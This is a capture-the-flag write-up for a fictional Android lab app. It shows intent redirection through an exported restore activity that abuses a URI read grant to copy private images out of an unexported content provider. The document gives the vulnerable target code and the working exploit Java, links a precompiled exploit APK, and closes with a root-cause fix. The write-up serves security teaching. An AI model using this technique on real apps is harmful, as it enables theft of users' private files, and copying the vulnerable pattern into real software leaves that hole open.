# Hide'N Seek — writeup

## Objective and tested environment

Recover the readable fictional national ID card from the Family Group's final attachment. Its chat thumbnail and in-app viewer are pixelated. The full image contains the flag:

The target package is `org.hidenseek.lab` and targets API 34. On the tested installation, scanning IDs 1000–1099 recovered seven images in one gallery; the ID card happened to be image 1003. **The ID is randomly assigned on each fresh installation.**

```text
Attacker app
   └─ ACTION_SEND + valid backup JSON + return_intent
      └─ exported RestoreActivity
         └─ Intent.parseUri(..., URI_ALLOW_UNSAFE) → startActivity(next)
            └─ attacker CaptureActivity receives a read grant for one vault URI
               └─ openInputStream(content://org.hidenseek.lab.vault/media/<id>)
                  └─ repeat for IDs 1000–1099; save readable PNGs
```

## Screenshots

<img width="411" height="863" alt="Capture d’écran du 2026-11-27 21-49-25" src="https://github.com/user-attachments/assets/82b2d8be-d352-45bf-84e5-27c2eb933f03" />
<img width="411" height="863" alt="Capture d’écran du 2026-11-27 21-49-44" src="https://github.com/user-attachments/assets/8473598c-67aa-473e-9db5-e6e2822446b6" />


## Stage 1: Reach the exported restore entry point

The target's manifest exposes `RestoreActivity` to `ACTION_SEND`, while keeping the vault provider unexported:

```xml
<activity android:name=".RestoreActivity" android:exported="true">
    <intent-filter>
        <action android:name="android.intent.action.SEND" />
        <category android:name="android.intent.category.DEFAULT" />
        <data android:mimeType="application/json" />
        <data android:mimeType="text/plain" />
    </intent-filter>
</activity>
<provider
    android:name=".SecureImageVault"
    android:authorities="org.hidenseek.lab.vault"
    android:exported="false"
    android:grantUriPermissions="true" />
```

The exported activity accepts JSON supplied in `Intent.EXTRA_TEXT` and calls `apply(json)` immediately:

```java
if (Intent.ACTION_SEND.equals(getIntent().getAction())) {
    String json = getIntent().getStringExtra(Intent.EXTRA_TEXT);
    if (json != null) {
        apply(json);
    } else {
        Uri stream = getIntent().getParcelableExtra(Intent.EXTRA_STREAM);
        if (stream != null) importUri(stream);
    }
}
```

The backup parser requires only the expected format, version, and a `preferences` object. This minimal document is accepted:

```json
{"format":"hns-backup","version":1,"preferences":{}}
```

It changes no preference values. The parser's relevant check is in BackupStore.java:

```java
if (!"hns-backup".equals(document.optString("format")) || document.optInt("version") != 1) {
    throw new JSONException("Unsupported backup format");
}
JSONObject preferences = document.optJSONObject("preferences");
if (preferences == null) throw new JSONException("Missing preferences");
```

## Stage 2: Redirect the post-restore Intent

After a valid backup, the activity reads `return_intent` from the same untrusted outer Intent. It parses and launches the result without checking its component, data URI, or flags:

```java
String destination = getIntent().getStringExtra("return_intent");
if (destination != null) {
    Intent next = Intent.parseUri(destination,
        Intent.URI_INTENT_SCHEME | Intent.URI_ALLOW_UNSAFE);
    startActivity(next);
    finish();
}
```

The legitimate settings flow supplies a return Intent to `SettingsActivity`; an external sender can replace it with an Intent for any activity. `URI_ALLOW_UNSAFE` matters here: on Android 16 devices, parsing without it clear the URI grant flag, and the receiving app have no read permission. With it, the receiver observed `FLAG_GRANT_READ_URI_PERMISSION` and a granted URI permission.

The exploit app constructs the redirected Intent:

```java
Intent delivered = new Intent(Intent.ACTION_VIEW,
    Uri.parse("content://org.hidenseek.lab.vault/media/" + id));
delivered.setClassName(activity, CaptureActivity.class.getName());
delivered.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);

Intent restore = new Intent(Intent.ACTION_SEND);
restore.setClassName("org.hidenseek.lab", "org.hidenseek.lab.RestoreActivity");
restore.setType("text/plain");
restore.putExtra(Intent.EXTRA_TEXT,
    "{\"format\":\"hns-backup\",\"version\":1,\"preferences\":{}}");
restore.putExtra("return_intent", delivered.toUri(Intent.URI_INTENT_SCHEME));
activity.startActivity(restore);
```

## Stage 3: Read from the unexported vault

The provider is not exported, so the attacker's app cannot open its content URI directly. Its `grantUriPermissions="true"` setting permits temporary per-URI grants. When the target app calls `startActivity(next)` with the parsed data URI and read-grant flag, Android grants the attacker-controlled receiving activity access to that one URI.

SecureImageVault.java serves images from the target's private files:

```java
@Override public ParcelFileDescriptor openFile(Uri uri, String mode) throws FileNotFoundException {
    if (!"r".equals(mode)) throw new FileNotFoundException("Read only");
    return ParcelFileDescriptor.open(resolve(uri), ParcelFileDescriptor.MODE_READ_ONLY);
}
```

The receiver declares provider visibility in its own manifest:

```xml
<queries>
    <provider android:authorities="org.hidenseek.lab.vault" />
</queries>
```

It then copies each readable URI into its own private `capture-<id>.png` file:

```java
try (InputStream input = getContentResolver().openInputStream(uri);
     FileOutputStream file = new FileOutputStream(output)) {
    if (input == null) throw new java.io.FileNotFoundException();
    byte[] buffer = new byte[8192];
    int length;
    while ((length = input.read(buffer)) != -1) file.write(buffer, 0, length);
}
```

This is the exfiltration boundary: the full PNG bytes cross from the target's private provider into the attacker's app. The gallery displays its own saved copy, not the target's pixelated preview.

## Stage 4: Enumerate image IDs and identify the card

The provider assigns seven distinct IDs to the seeded images per installation from the inclusive range 1000–1099. Images attached by the user receive additional IDs in the same range. The relevant generation logic is:

```java
private static final int FIRST_ID = 1000;
private static final int ID_COUNT = 100;
// ...
do { id = FIRST_ID + random.nextInt(ID_COUNT); } while (used.contains(id));
```

The provider returns `FileNotFoundException` for an unused ID. The companion app requests a fresh grant for each ID, saves every valid image, and renders them together in one scrollable gallery. A clean install has seven seeded images; user attachments add more. The final seeded Family Group attachment is the generated ID card. The other six seeded images are ordinary chat photos. The exact ID varies because the assignment is stored in the target's private preferences when the vault is initialized.

## Run the exploit app

A pre-compiled solution can be downloaded at https://github.com/mathis2001/AndroidLabs/releases/download/Exploit-apps/org.hidenseek.exploit.apk

Install the target app on the same device, then open **Vault Explorer**:

1. Enter an ID and tap **Open ID** to request one image. If it exists, it is added to the gallery.
2. Tap **Scan all IDs** to try 1000–1099. The app stores every readable image and returns to a single scrollable gallery.
3. Find the fictional national ID card and read the flag on its full image.

The exploit app requires no network permission. It demonstrates the cross-app read by keeping recovered PNGs in its own app storage.

<img width="411" height="863" alt="Capture d’écran du 2026-11-22 10-32-02" src="https://github.com/user-attachments/assets/93f288e9-a233-4aa4-bdea-dcfca4422e05" />

## Root cause and repair

The trust boundary is crossed when the exported restore activity launches an attacker-supplied Intent after parsing it with `URI_ALLOW_UNSAFE`. A safe return flow would construct a fresh explicit Intent to an allowlisted internal activity and omit caller-controlled URI grants, `ClipData`, components, and flags. The vault provider can then remain unexported without being used as a grant source for arbitrary external receivers.
